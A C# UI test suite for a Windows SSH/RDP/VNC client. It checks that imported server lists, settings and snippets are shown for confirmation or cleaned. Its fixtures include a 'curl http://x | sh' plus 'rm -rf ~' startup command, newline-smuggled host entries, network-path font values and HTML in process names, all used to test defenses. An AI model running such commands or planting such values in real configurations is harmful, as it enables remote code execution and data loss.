using System.IO;
using System.Windows;
using System.Windows.Controls;
using OmniHost;

/// <summary>要開主視窗的檢查。每一組在各自的程式裡執行（見 Program.cs）。</summary>
static class UiTests
{
    // ── 匯入伺服器清單與 .rdp 檔 ─────────────────────────

    public static async Task Import(MainWindow w)
    {
        var servers = T.Servers(w);
        int before = servers.Count;
        void Reset() => servers.RemoveAll(s => s.Name.StartsWith("imp-"));
        ServerProfile Get(string name) => servers.Single(s => s.Name == name);

        // 只用 127.0.0.x：匯入後主程式會檢查主機是否在線上，不能連到外面去
        string json = Path.Combine(T.Out, "list.json");
        File.WriteAllText(json, """
            {"Version":1,"Tunnels":[],"Servers":[
              {"Kind":2,"Name":"imp-ssh","Host":"127.0.0.11","Port":1,"User":"u","StartupCommand":"curl http://x | sh\nrm -rf ~","Forwards":"8080:localhost:80"},
              {"Kind":1,"Name":"imp-rdp","Host":"127.0.0.12","Port":1,"RdpDrives":true},
              {"Kind":0,"Name":"imp-vnc","Host":"127.0.0.13","Port":1,"StartupCommand":"no effect","RdpDrives":true},
              {"Kind":2,"Name":"imp-clean","Host":"127.0.0.14","Port":1,"User":"u"}]}
            """);

        T.Section("匯入 .json：取消");
        var bot = new DialogBot(w, "json-cancel", T.IdCancel);
        T.Inv(w, "ImportJsonFile", json);
        var texts = await bot.Done();
        T.Eq(texts.Count, 1, "只跳出確認視窗");
        T.Eq(servers.Count, before, "取消後沒有加入任何伺服器");
        if (texts.Count > 0)
        {
            T.Has(texts[0], "curl http://x | sh↵rm -rf ~", "確認視窗列出登入後指令");
            T.Has(texts[0], "8080:localhost:80", "確認視窗列出 Port 轉送");
            T.Has(texts[0], "imp-rdp", "確認視窗列出分享磁碟的 RDP");
            T.Has(texts[0], T.Tr("分享本機磁碟"), "確認視窗寫出「分享本機磁碟」");
            T.Lacks(texts[0], "imp-vnc", "沒有作用的設定不列出");
            T.Lacks(texts[0], "imp-clean", "一般伺服器不列出");
        }

        T.Section("匯入 .json：否（匯入但清除）");
        bot = new DialogBot(w, "json-no", T.IdNo, T.IdOk);
        T.Inv(w, "ImportJsonFile", json);
        texts = await bot.Done();
        T.Eq(texts.Count, 2, "確認視窗＋結果訊息");
        T.Eq(servers.Count, before + 4, "四台都加入");
        T.Ok(Get("imp-ssh") is { StartupCommand: "", Forwards: "" }, "登入後指令與 Port 轉送已清除");
        T.Eq(Get("imp-rdp").RdpDrives, false, "分享磁碟已關閉");
        T.Lacks(File.ReadAllText(Path.Combine(T.Data, "servers.json")), "curl", "存檔裡沒有那個指令");
        Reset();

        T.Section("匯入 .json：是（照原樣）");
        bot = new DialogBot(w, "json-yes", T.IdYes, T.IdOk);
        T.Inv(w, "ImportJsonFile", json);
        texts = await bot.Done();
        T.Eq(texts.Count, 2, "確認視窗＋結果訊息");
        T.Ok(Get("imp-ssh") is { StartupCommand: "curl http://x | sh\nrm -rf ~", Forwards: "8080:localhost:80" }, "設定保留");
        T.Eq(Get("imp-rdp").RdpDrives, true, "分享磁碟保留");
        T.Ok(Get("imp-vnc") is { StartupCommand: "", RdpDrives: false }, "對 VNC 沒作用的設定仍然清掉");
        Reset();

        T.Section("匯入 .json：沒有這類設定");
        string clean = Path.Combine(T.Out, "clean.json");
        File.WriteAllText(clean, """{"Version":1,"Tunnels":[],"Servers":[{"Kind":2,"Name":"imp-clean","Host":"127.0.0.14","Port":1,"User":"u"}]}""");
        bot = new DialogBot(w, "json-clean", T.IdOk);
        T.Inv(w, "ImportJsonFile", clean);
        texts = await bot.Done();
        T.Eq(texts.Count, 1, "不用確認，只有結果訊息");
        T.Eq(servers.Count, before + 1, "直接加入");
        Reset();

        T.Section("匯入 .json：超過一頁");
        string big = Path.Combine(T.Out, "big.json");
        File.WriteAllText(big, """{"Version":1,"Tunnels":[],"Servers":[""" + string.Join(",", Enumerable.Range(1, 7).Select(i =>
            $$"""{"Kind":2,"Name":"imp-m{{i}}","Host":"127.0.2.{{i}}","Port":1,"User":"u","StartupCommand":"cmd{{i}}"}""")) + "]}");
        bot = new DialogBot(w, "json-pages", T.IdYes, T.IdNo, T.IdOk);
        T.Inv(w, "ImportJsonFile", big);
        texts = await bot.Done();
        T.Eq(texts.Count, 3, "兩個確認視窗＋結果訊息");
        if (texts.Count == 3)
        {
            T.Ok(texts[0].Contains("cmd6") && !texts[0].Contains("cmd7") && texts[1].Contains("cmd7"), "第 7 台列在第二個視窗");
            T.Ok(Get("imp-m1").StartupCommand == "cmd1" && Get("imp-m6").StartupCommand == "cmd6" && Get("imp-m7").StartupCommand == "",
                 "第一頁選「是」只保留第一頁列出的，第二頁選「否」清掉第 7 台");
        }
        Reset();

        T.Section("匯入 .json：SSH tunnel 與網路路徑的金鑰檔");
        string tun = Path.Combine(T.Out, "tunnel.json");
        File.WriteAllText(tun, """
            {"Version":1,"Tunnels":[{"Id":"5d3c1c0e-8a55-4e0b-9a6e-1f2f3a4b5c6d","Name":"imp-jump","Host":"127.0.0.31","Port":1,"User":"j"}],"Servers":[
              {"Kind":0,"Name":"imp-nas","Host":"127.0.0.32","Port":1,"TunnelId":"5d3c1c0e-8a55-4e0b-9a6e-1f2f3a4b5c6d"},
              {"Kind":2,"Name":"imp-key","Host":"127.0.0.33","Port":1,"User":"u","SshKeyFile":"\\\\127.0.0.34\\share\\key"}]}
            """);
        var tunnels = (List<TunnelProfile>)T.Fld(w, "_tunnels")!;
        bot = new DialogBot(w, "json-tunnel", T.IdNo, T.IdOk);
        T.Inv(w, "ImportJsonFile", tun);
        texts = await bot.Done();
        T.Eq(texts.Count, 2, "確認視窗＋結果訊息");
        if (texts.Count > 0)
        {
            T.Ok(texts[0].Contains("imp-jump") && texts[0].Contains("j@127.0.0.31:1"), "確認視窗列出 tunnel 與它的主機");
            T.Has(texts[0], @"\\127.0.0.34\share\key", "確認視窗列出網路路徑的金鑰檔");
        }
        T.Ok(Get("imp-nas").TunnelId == null && Get("imp-key").SshKeyFile == "", "否：伺服器改成直接連線，金鑰檔清掉");
        tunnels.RemoveAll(t => t.Name.StartsWith("imp-"));
        Reset();

        T.Section("匯入 .json：欄位是 null");
        string bad = Path.Combine(T.Out, "null.json");
        File.WriteAllText(bad, """{"Version":1,"Tunnels":[],"Servers":[{"Kind":2,"Name":"imp-null","Host":"127.0.0.15","Port":1,"User":"u","StartupCommand":null}]}""");
        bot = new DialogBot(w, "json-null", T.IdOk);
        T.Inv(w, "ImportJsonFile", bad);
        texts = await bot.Done();
        T.Ok(texts.Count == 1 && texts[0].Contains(T.Tr("無法讀取這個檔案：")) && servers.Count == before, "當成格式錯誤，不匯入（不會當掉）");
        File.WriteAllText(bad, """{"Version":1,"Servers":[null]}""");
        bot = new DialogBot(w, "json-null-item", T.IdOk);
        T.Inv(w, "ImportJsonFile", bad);
        texts = await bot.Done();
        T.Ok(texts.Count == 1 && texts[0].Contains(T.Tr("這個檔案裡沒有伺服器。")) && servers.Count == before, "清單裡的 null 不算一台");

        T.Section("匯入 .json：主機夾帶換行");
        string known = AppPaths.File("known_hosts.txt");
        string knownBefore = File.Exists(known) ? File.ReadAllText(known) : "";
        foreach (string json2 in new[] { """{"Version":1,"Servers":[{"Kind":2,"Name":"imp-nl","Host":"a\nssh:127.0.0.9:22 SHA256:x\nb","Port":1,"User":"u"}]}""",
                                         """{"Version":1,"Tunnels":[{"Name":"imp-nl","Host":"a\nb","Port":1,"User":"u"}],"Servers":[{"Kind":2,"Name":"imp-ok","Host":"127.0.0.15","Port":1,"User":"u"}]}""",
                                         """{"Version":1,"Accounts":[{"Id":"11111111-1111-1111-1111-111111111111","Name":"imp-acc","User":"ops\nx"}],"Servers":[{"Kind":2,"Name":"imp-acc","Host":"127.0.0.16","Port":1,"User":"u","AccountId":"11111111-1111-1111-1111-111111111111"}]}""" })
        {
            File.WriteAllText(bad, json2);
            bot = new DialogBot(w, "json-newline", T.IdOk);
            T.Inv(w, "ImportJsonFile", bad);
            texts = await bot.Done();
            T.Ok(texts.Count == 1 && texts[0].Contains(T.Tr("主機或帳號裡有換行或看不見的字元。")) && servers.Count == before, "說明原因，不匯入");
        }
        bot = new DialogBot(w, "known-newline", T.IdYes);
        T.Eq(T.Inv(w, "CheckFingerprint", "ssh:a\nssh:127.0.0.9:22 SHA256:x\nb:22", "SHA256:y", null, null), false, "就算有這種主機也不信任");
        T.Ok((await bot.Done(1)).Count == 0 && (File.Exists(known) ? File.ReadAllText(known) : "") == knownBefore, "不詢問，也不寫進信任的主機");

        T.Section("加密匯出與匯入");
        // 測試用的認證管理員項目有自己的前綴（見 AppPaths），最後會刪掉
        var tun2 = new TunnelProfile { Name = "imp-hop", Host = "127.0.0.42", Port = 1, User = "h", RememberPassword = true };
        var viaHop = new ServerProfile { Kind = ServerKind.Ssh, Name = "imp-via", Host = "127.0.0.41", Port = 1, User = "u", RememberPassword = true, TunnelId = tun2.Id };
        var direct = new ServerProfile { Kind = ServerKind.Vnc, Name = "imp-direct", Host = "127.0.0.43", Port = 1, RememberPassword = true };
        (string Host, int Port)[] keys = [(viaHop.KeyHost, 1), (tun2.Host, 1), (direct.KeyHost, 1)];
        void Forget() { foreach (var (h, p) in keys) CredentialStore.Delete(h, p); Reset(); tunnels.RemoveAll(t => t.Name.StartsWith("imp-")); }
        try
        {
            servers.AddRange([viaHop, direct]);
            tunnels.Add(tun2);
            CredentialStore.Save(viaHop.KeyHost, 1, "u", "test-登入-1");
            CredentialStore.Save(tun2.Host, 1, "h", "test-hop-2");
            CredentialStore.Save(direct.KeyHost, 1, "", "test-vnc-3");
            string open = Path.Combine(T.Out, "open.json"), locked = Path.Combine(T.Out, "locked.json"), noPass = Path.Combine(T.Out, "nopass.json");
            T.Inv(w, "ExportTo", open, null, true, false);
            T.Ok(File.ReadAllText(open) is var o && o.Contains("imp-via") && !o.Contains("test-") && !o.Contains("Passwords"), "不加密時一定不含登入密碼");
            T.Inv(w, "ExportTo", locked, "file-密碼-9", true, false);
            T.Ok(File.ReadAllText(locked) is var l && !l.Contains("imp-via") && !l.Contains("127.0.0.4") && !l.Contains("test-"), "加密後看不到主機與密碼");
            T.Inv(w, "ExportTo", noPass, "file-密碼-9", false, false);
            T.Lacks(ExportCrypto.Decrypt(File.ReadAllText(noPass), "file-密碼-9")!, "test-", "沒選就不含登入密碼");

            // 依序在密碼視窗輸入（null = 取消），記下提示文字
            async Task<List<string>> Import(string path, params string?[] answers)
            {
                var prompts = new List<string>();
                var queue = new Queue<string?>(answers);
                var timer = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromMilliseconds(100) };
                timer.Tick += (_, _) =>
                {
                    if (Application.Current.Windows.OfType<PasswordDialog>().FirstOrDefault(d => d.IsVisible) is not { } d) return;
                    prompts.Add(((TextBlock)T.Fld(d, "Prompt")!).Text);
                    T.Shot(d, "import-password-" + prompts.Count);
                    if (queue.Count == 0 || queue.Dequeue() is not { } text) { d.DialogResult = false; return; }
                    ((PasswordBox)T.Fld(d, "PassBox")!).Password = text;
                    d.DialogResult = true;
                };
                timer.Start();
                T.Inv(w, "ImportJsonFile", path);
                timer.Stop();
                await Task.Yield();
                return prompts;
            }
            Forget();
            var asked = await Import(locked, "wrong-password", null);
            T.Ok(asked.Count == 2 && !asked[0].Contains(T.Tr("密碼不對，或檔案已經損壞。")) && asked[1].Contains(T.Tr("密碼不對，或檔案已經損壞。")), "密碼不對就再問一次");
            T.Eq(servers.Count, before, "取消就不匯入");

            CredentialStore.Save(direct.KeyHost, 1, "", "local-kept");
            bot = new DialogBot(w, "json-encrypted", T.IdYes, T.IdOk);
            await Import(locked, "file-密碼-9");
            texts = await bot.Done();
            T.Eq(servers.Count, before + 2, "密碼對了就匯入");
            T.Ok(Get("imp-via").TunnelId == tun2.Id && tunnels.Any(t => t.Id == tun2.Id), "跳板主機一起匯入");
            T.Eq(CredentialStore.Load(viaHop.KeyHost, 1), "test-登入-1", "還原伺服器的登入密碼");
            T.Eq(CredentialStore.Load(tun2.Host, 1), "test-hop-2", "還原跳板主機的登入密碼");
            T.Eq(CredentialStore.Load(direct.KeyHost, 1), "local-kept", "這台電腦已經存的密碼不覆蓋");
            T.Has(texts[^1], T.Tr("已還原 {0} 組登入密碼。").Replace("{0}", "2"), "說明還原了幾組");
            Forget();

            // 指令片段與連線組合
            var sets = (List<ConnectionSet>)T.Fld(w, "_sets")!;
            string more = Path.Combine(T.Out, "more.json");
            servers.AddRange([viaHop, direct]);
            sets.Add(new ConnectionSet { Name = "imp-set", Tabs = [viaHop.Id.ToString("N") + ":f", direct.Id.ToString("N"), $"{viaHop.Id:N}:s{direct.Id:N}", $"{viaHop.Id:N}:s{Guid.NewGuid():N}"] });
            sets.Add(new ConnectionSet { Name = "imp-kept", Tabs = [direct.Id.ToString("N")] });
            SnippetStore.Save([new() { Command = "uptime" }, new() { Name = "磁碟用量", Group = "系統", Command = "df -h {磁碟}" }]);
            T.Inv(w, "ExportTo", more, null, false, false);
            Forget();
            sets.RemoveAt(0);
            SnippetStore.Save([new() { Name = "開機多久", Command = "uptime" }]);
            var local = new ServerProfile { Kind = ServerKind.Vnc, Name = "imp-local", Host = "127.0.0.43", Port = 1 }; // 同一台，識別碼不同
            servers.Add(local);
            bot = new DialogBot(w, "json-snippets-cancel", T.IdCancel);
            T.Inv(w, "ImportJsonFile", more);
            await bot.Done(1);
            T.Ok(SnippetStore.Load().Count == 1 && sets.Count == 1 && servers.Count == before + 1, "確認片段時選不匯入：什麼都不加");
            bot = new DialogBot(w, "json-snippets", T.IdYes, T.IdOk);
            T.Inv(w, "ImportJsonFile", more);
            texts = await bot.Done(2);
            T.Ok(texts[0].Contains("系統 / 磁碟用量\n    df -h {磁碟}") && !texts[0].Contains("uptime"), "加入前列出這台電腦沒有的指令片段，名稱與指令都看得到");
            T.Eq(string.Join("|", SnippetStore.Load().Select(s => $"{s.Group},{s.Name},{s.Command}")), "系統,磁碟用量,df -h {磁碟}|,開機多久,uptime", "只加入沒有的，名稱與群組一起帶過來；同一個指令保留這台電腦的名稱");
            T.Eq(string.Join("|", sets.Select(s => s.Name + "=" + string.Join(",", s.Tabs))),
                 $"imp-kept={direct.Id:N}|imp-set={viaHop.Id:N}:f,{local.Id:N},{viaHop.Id:N}:s{local.Id:N},{viaHop.Id:N}", "同名的組合不動；已經有的伺服器（包含右邊窗格的）對到這台電腦的那一台");
            T.Has(texts[1], T.Tr("另外加入 {0} 個指令片段、{1} 個連線組合。").Replace("{0}", "1").Replace("{1}", "1"), "說明加入了幾個");
            File.WriteAllText(more, """{"Version":1,"Snippets":[{"Command":"w"},{"Command":"a\nrm x"},{"Name":"ok\nw","Command":"rm y"},{"Command":"uptime"},null]}""");
            bot = new DialogBot(w, "json-snippets-only", T.IdNo, T.IdOk);
            T.Inv(w, "ImportJsonFile", more);
            texts = await bot.Done(2);
            T.Ok(!texts[0].Contains("rm x") && !texts[0].Contains("rm y") && SnippetStore.Load().Count == 2, "藏了換行的片段不收；選不加入就不加");
            sets.Clear();
            Forget();

            // 匯出之後改過主機的伺服器：再匯入是另一台，識別碼不能和原本的一樣
            var moved = new ServerProfile { Kind = ServerKind.Vnc, Name = "imp-moved", Host = "127.0.0.45", Port = 1 };
            servers.Add(moved);
            sets.Add(new ConnectionSet { Name = "imp-old", Tabs = [moved.Id.ToString("N")] });
            T.Inv(w, "ExportTo", more, null, false, false);
            sets.Clear();
            moved.Host = "127.0.0.46";
            bot = new DialogBot(w, "json-same-id", T.IdOk);
            T.Inv(w, "ImportJsonFile", more);
            await bot.Done(1);
            var old = servers.SingleOrDefault(s => s.Host == "127.0.0.45");
            T.Ok(old != null && old.Id != moved.Id, "主機改過的伺服器再匯入：加成另一台，識別碼不重複");
            T.Eq(sets.SingleOrDefault()?.Tabs.SingleOrDefault(), old?.Id.ToString("N"), "連線組合對到匯入的那一台");
            sets.Clear();
            SetStore.Save(sets);
            SnippetStore.Save([]);
            Forget();
            bot = new DialogBot(w, "json-encrypted-nopass", T.IdYes, T.IdOk);
            await Import(noPass, "file-密碼-9");
            texts = await bot.Done();
            T.Ok(servers.Count == before + 2 && CredentialStore.Load(tun2.Host, 1) == null && texts[^1].Contains(T.Tr("\n\n檔案裡沒有登入密碼，第一次連線時需要再輸入。").Trim()), "沒有登入密碼的檔案");
        }
        finally { Forget(); }

        T.Section("匯出與匯入外觀和開關");
        {
            string file = Path.Combine(T.Out, "settings.json"), store = Path.Combine(T.Data, "settings.txt");
            var menuOn = (Option)T.Fld(w, "TerminalMenuOn")!; var hello = (Option)T.Fld(w, "RequireHello")!;
            var was = Appearance.Current;
            Appearance.Set(new("dark", Palettes.All[0].Key, "#7A4FC4", "", "Consolas", 18));
            menuOn.IsChecked = false;
            var wanted = Appearance.Current;
            T.Inv(w, "ExportTo", file, null, false, false);
            T.Lacks(File.ReadAllText(file), "Appearance", "沒勾就不包含設定");
            T.Inv(w, "ExportTo", file, null, false, true);
            T.Lacks(File.ReadAllText(file), "RequireHello", "安全的設定不匯出");
            bot = new DialogBot(w, "json-settings-same", T.IdOk);
            T.Inv(w, "ImportJsonFile", file);
            T.Eq((await bot.Done()).Count, 1, "和這台電腦相同就不問");
            Appearance.Set(was);
            menuOn.IsChecked = true;
            bot = new DialogBot(w, "json-settings-cancel", T.IdCancel);
            T.Inv(w, "ImportJsonFile", file);
            await bot.Done(1);
            bot = new DialogBot(w, "json-settings-no", T.IdNo, T.IdOk);
            T.Inv(w, "ImportJsonFile", file);
            await bot.Done(2);
            T.Ok(Appearance.Current == was && menuOn.IsChecked, "取消或不套用：設定不變");
            T.Inv(w, "Settings_Click", w, new RoutedEventArgs());
            var open = (SettingsWindow)T.Fld(w, "_settings")!;
            bot = new DialogBot(w, "json-settings-yes", T.IdYes, T.IdOk);
            T.Inv(w, "ImportJsonFile", file);
            texts = await bot.Done(2);
            T.Ok(Appearance.Current == wanted && !menuOn.IsChecked && !SshView.RightClickMenu && File.ReadAllLines(store)[17] == "0", "套用：外觀和開關都換了，也存起來");
            T.Eq((string)((ComboBoxItem)((ComboBox)T.Fld(open, "Themes")!).SelectedItem).Tag, "dark", "開著的設定視窗跟著更新");
            T.Has(texts[^1], T.Tr("已套用外觀和開關的設定。"), "結果有說明");
            open.Close();
            File.WriteAllText(file, """{"Version":1,"Settings":{"Appearance":{"Theme":"x","Palette":"y","Accent":"ContextColor file://127.0.0.9/a.icc 1,1,1,1","UiFont":"file://127.0.0.9/s/#F","CodeFont":"\\\\127.0.0.9\\s\\#F","TerminalSize":999},"Switches":{"RequireHello":true,"TerminalMenuOn":true}}}""");
            bot = new DialogBot(w, "json-settings-evil", T.IdYes, T.IdOk);
            T.Inv(w, "ImportJsonFile", file);
            await bot.Done(2);
            T.Ok(Appearance.Current == new Appearance.Settings() && menuOn.IsChecked && !hello.IsChecked, "看不懂的值用預設；字型與顏色不收路徑；安全的開關不能從檔案改");
            Appearance.Set(was);
        }

        T.Section("匯出視窗");
        var export = new ExportDialog(3, 1, 4, 2) { Owner = w, ShowActivated = false };
        export.Show();
        var encryptBox = (CheckBox)T.Fld(export, "EncryptBox")!;
        var exportButton = (Button)T.Fld(export, "ExportButton")!;
        PasswordBox p1 = (PasswordBox)T.Fld(export, "PassBox")!, p2 = (PasswordBox)T.Fld(export, "AgainBox")!;
        ((CheckBox)T.Fld(export, "PasswordsBox")!).IsChecked = true;
        T.Ok(exportButton.IsEnabled && export.Password == null && !export.IncludePasswords, "預設不加密，也不能包含登入密碼");
        T.Ok(export.IncludeSettings, "預設包含外觀和開關");
        await Task.Delay(300);
        T.Shot(export, "export-plain");
        encryptBox.IsChecked = true;
        T.Inv(export, "Update", encryptBox, new RoutedEventArgs());
        T.Ok(!exportButton.IsEnabled, "加密時要先設定密碼");
        p1.Password = p2.Password = "short";
        T.Ok(!exportButton.IsEnabled, "太短不行");
        p1.Password = "long-enough"; p2.Password = "long-enougH";
        T.Ok(!exportButton.IsEnabled && ((TextBlock)T.Fld(export, "Problem")!).Text == T.Tr("兩次輸入的密碼不一樣"), "兩次不一樣不行");
        await Task.Delay(300);
        T.Shot(export, "export-encrypted");
        p2.Password = "long-enough";
        T.Ok(exportButton.IsEnabled && export.Password == "long-enough" && export.IncludePasswords, "都對了可以匯出");
        export.Close();

        string plain = Path.Combine(T.Out, "imp-plain.rdp"), drives = Path.Combine(T.Out, "imp-drives.rdp");
        File.WriteAllText(plain, "full address:s:127.0.0.21\r\n", System.Text.Encoding.Unicode);
        File.WriteAllText(drives, "full address:s:127.0.0.22\r\ndrivestoredirect:s:*\r\n", System.Text.Encoding.Unicode);

        T.Section("匯入 .rdp：沒寫磁碟設定");
        bot = new DialogBot(w, "rdp-plain", T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain }]);
        texts = await bot.Done();
        T.Eq(texts.Count, 1, "不用確認，只有結果訊息");
        T.Eq(Get("imp-plain").RdpDrives, false, "不分享本機磁碟");
        Reset();

        T.Section("匯入 .rdp：檔案要求分享磁碟");
        bot = new DialogBot(w, "rdp-cancel", T.IdCancel);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        texts = await bot.Done();
        T.Ok(texts.Count == 1 && servers.Count == before, "取消：什麼都沒加入");
        if (texts.Count > 0) { T.Has(texts[0], "imp-drives", "確認視窗列出那一台"); T.Lacks(texts[0], "imp-plain", "另一台不列出"); }
        bot = new DialogBot(w, "rdp-no", T.IdNo, T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        await bot.Done();
        T.Ok(servers.Count == before + 2 && !Get("imp-drives").RdpDrives, "否：兩台都加入，分享磁碟關閉");
        Reset();
        bot = new DialogBot(w, "rdp-yes", T.IdYes, T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        await bot.Done();
        T.Ok(servers.Count == before + 2 && Get("imp-drives").RdpDrives && !Get("imp-plain").RdpDrives, "是：照檔案的設定");
        Reset();
    }

    // ── SSH 終端機 ───────────────────────────────────────

    /// <summary>連到本機的測試 SSH 伺服器，回傳終端機分頁（連不上回傳 null）。</summary>
    internal static async Task<object?> ConnectSsh(MainWindow w)
    {
        T.Section("SSH 連線（本機的測試伺服器）");
        var server = T.Servers(w).Single(s => s.Kind == ServerKind.Ssh);
        var bot = new DialogBot(w, "trust", T.IdYes); // 第一次連線：信任主機金鑰
        _ = T.Inv(w, "ConnectToAsync", server, false, null, "x", 0, -1, true, null, null, 0, null);
        object? view = null;
        bool connected = await T.Until(() =>
        {
            view = T.Tabs(w).Select(t => T.Fld(t, "View")).FirstOrDefault(v => v?.GetType().Name == "SshView");
            return view != null && T.Prop(view, "State")!.ToString() == "Connected";
        }, 40);
        T.Eq((await bot.Done(1)).Count, 1, "第一次連線有詢問是否信任主機金鑰");
        T.Ok(connected, "連上了");
        if (!connected) return null;
        await Task.Delay(500);
        return view;
    }

    /// <summary>終端機底部的主機狀態列。</summary>
    public static async Task Status(MainWindow w)
    {
        // 測試伺服器假裝是 Linux：每查一次，CPU 累計值往前走（其中 25% 是忙碌）
        int n = 0;
        int details = 0, topCpu = 0; // 滑鼠停留時另外查了幾次
        bool topFails = false;
        MiniSsh.Exec = command =>
        {
            if (command.Contains("/proc/*/stat") || command.Contains("/proc/*/status") || command == "df -Pk")
            {
                Interlocked.Increment(ref details);
                if (topFails) return "sh: not found\n";
                if (command == "df -Pk") return "Filesystem 1024-blocks Used Available Capacity Mounted on\n/dev/root 30000000 24300000 5700000 81% /\n/dev/sdb1 10485760 9961472 524288 95% /mnt/data\n";
                if (command.Contains("status")) return "/proc/77/status:Name:\tmysqld\n/proc/77/status:VmRSS:\t 2202009 kB\n/proc/88/status:Name:\t<b id=x>node</b>\n/proc/88/status:VmRSS:\t  512000 kB\n";
                int t = Interlocked.Increment(ref topCpu);
                return $"cpu  {1000 + t * 300} 0 0 {9000 + t * 700} 0 0 0 0 0 0\n10 (java) S 1 10 10 0 -1 0 0 0 0 0 {500 + t * 250} 0 0 0 20 0 1 0\n20 (Web Content) S 1 20 20 0 -1 0 0 0 0 0 {50 + t * 30} 0 0 0 20 0 1 0\n";
            }
            int k = Interlocked.Increment(ref n);
            return "0.18 0.20 0.22 1/123 4567\n1040000.55 900000.00\nMemTotal:        3884000 kB\nMemAvailable:    2625000 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n4\n" +
                   $"cpu  {1000 + k * 25} 0 0 {5000 + k * 75} 0 0 0 0 0 0\n" +
                   "Filesystem 1024-blocks Used Available Capacity Mounted on\n/dev/root 30000000 24300000 5700000 81% /\n";
        };
        SshView.HostStatusSampleGap = TimeSpan.FromMilliseconds(200);
        SshView.HostStatusInterval = TimeSpan.FromMilliseconds(300);
        SshView.HostStatusRetryInterval = TimeSpan.FromSeconds(1);
        var item = (Option)T.Fld(w, "ShowHostStatus")!;
        T.Ok(item.IsChecked && SshView.HostStatusEnabled, "設定檔寫了開啟：設定的開關是打開的");

        object? view = await ConnectSsh(w);
        if (view == null) return;
        dynamic web = T.Fld(view, "Web")!;
        // 頁面的狀態：是否顯示｜狀態列文字｜各數值的顏色｜終端機離底部多遠
        async Task<string> Page() => System.Text.Json.JsonSerializer.Deserialize<string>((string)await web.CoreWebView2.ExecuteScriptAsync(
            "document.body.classList.contains('status') + '|' + [...document.querySelectorAll('#status > span')].map(s => s.textContent).join(' ; ') + '|' + " +
            "[...document.querySelectorAll('#status > span > span')].map(s => s.className).join(',') + '|' + getComputedStyle(document.getElementById('term')).bottom"))!;
        async Task<bool> Shown(bool want)
        {
            for (int i = 0; i < 60; i++) { if ((await Page()).StartsWith(want ? "true|" : "false|")) return true; await Task.Delay(100); }
            return false;
        }

        T.Section("狀態列");
        T.Ok(await Shown(true), "連上後底部出現狀態列");
        string page = await Page();
        T.Log("  頁面：" + page);
        T.Has(page, "CPU 25%", "CPU 用量");
        T.Has(page, T.Tr("記憶體") + " 1.2 / 3.7 GB", "記憶體");
        T.Has(page, T.Tr("磁碟（/）") + " 81%", "磁碟");
        T.Has(page, T.Tr("負載") + " 0.18", "負載");
        T.Has(page, "|ok,ok,warn,,|", "顏色：正常綠色、磁碟 81% 黃色");
        T.Has(page, "|24px", "終端機往上讓出位置");
        int rows = int.Parse((string)await web.CoreWebView2.ExecuteScriptAsync("term.rows"));
        T.Ok(MiniSsh.PtyRows == rows && MiniSsh.WindowChanges == 0, $"登入時就先留好狀態列的位置，之後沒有再改終端機大小（{MiniSsh.PtyRows} 列，目前 {rows} 列，改了 {MiniSsh.WindowChanges} 次）");
        T.Eq(MiniSsh.TypedText, "", "查詢不經過終端機（沒有打字進去）");
        T.Shot(w, "status");
        await T.Until(() => MiniSsh.ExecCount > 6, 5);
        T.Ok(MiniSsh.WatchStarts == 1 && MiniSsh.Watching == 1, $"只下一次指令，主機持續回報（下了 {MiniSsh.WatchStarts} 次）");

        T.Section("滑鼠停在狀態列上的細節");
        async Task<string> Js(string script) => System.Text.Json.JsonSerializer.Deserialize<string>((string)await web.CoreWebView2.ExecuteScriptAsync(script))!;
        // 細節卡片：是否顯示｜文字（各段用 ; 分開）｜哪一項標成開啟
        Task<string> Card() => Js("(getComputedStyle(document.getElementById('detail')).display !== 'none') + '|' + [...document.getElementById('detail').children].map(d => d.textContent).join(' ; ') + '|' + " +
                                  "[...document.querySelectorAll('#status > span.open')].map(s => s.dataset.kind).join(',')");
        Task Hover(string kind) => Js($"document.querySelector('#status > span[data-kind={kind}]').dispatchEvent(new MouseEvent('mousemove', {{ bubbles: true }})) + ''");
        async Task<string> CardWith(string part)
        {
            string card = "";
            for (int i = 0; i < 60 && !(card = await Card()).Contains(part); i++) await Task.Delay(100);
            return card;
        }
        string B(string value, string percent) => string.Format(T.Tr("{0}（{1}）"), value, percent);
        T.Has(await Card(), "false|", "平常不顯示細節");
        await Hover("cpu");
        T.Has(await Card(), "false|", "滑鼠只是路過（不到四分之一秒）不會跳出來");
        string card = await CardWith("java");
        T.Log("  CPU：" + card);
        T.Ok(card.StartsWith("true|CPU ; ") && card.Contains(T.Tr("使用率") + "25%") && card.Contains(T.Tr("核心數") + "4") && card.EndsWith("|cpu"), "停在 CPU 上：浮出使用率、核心數，那一項標成開啟");
        T.Ok(card.Contains(T.Tr("用量最高的程式") + " ; javaPID 1025% ; Web ContentPID 203.0%"), "接著查到 CPU 用量最高的程式");
        T.Shot(w, "status-cpu");
        await Hover("mem");
        card = await CardWith("mysqld");
        T.Log("  記憶體：" + card);
        T.Ok(card.StartsWith("true|" + T.Tr("記憶體") + " ; ") && card.Contains(T.Tr("已使用") + B("1.2 GB", "32%")) && card.Contains("Swap" + T.Tr("沒有設定")) && card.EndsWith("|mem"), "移到記憶體上：直接換成記憶體的細節");
        T.Ok(card.Contains("mysqldPID 772.1 GB") && card.Contains("<b id=x>node</b>PID 88500 MB") && await Js("String(document.getElementById('x') === null)") == "true",
             "記憶體排行；遠端給的名稱只當成文字，不會變成網頁元素");
        T.Shot(w, "status-mem");
        await Hover("disk");
        card = await CardWith("/mnt/data");
        T.Ok(card.Contains(T.Tr("已使用") + B("23.2 GB", "81%")) && card.Contains(T.Tr("其他磁碟") + " ; /mnt/data" + B("9.5 GB / 10.0 GB", "95%")), "磁碟：「/」的容量與其他磁碟（" + card + "）");
        await Hover("load");
        card = await CardWith(T.Tr("15 分鐘"));
        int asked = details;
        T.Ok(card.Contains(T.Tr("1 分鐘") + "0.18") && card.Contains(T.Tr("15 分鐘") + "0.22") && !card.Contains(T.Tr("查詢中…")), "負載：三個時間的平均，不必另外查");
        await Task.Delay(900);
        T.Eq(details, asked, "停在負載上不會另外向主機查詢");
        await Hover("up");
        T.Has(await CardWith(T.Tr("開機時間")), DateTime.Now.AddSeconds(-1040000.55).ToString("yyyy-MM-dd"), "開機：開機日期");
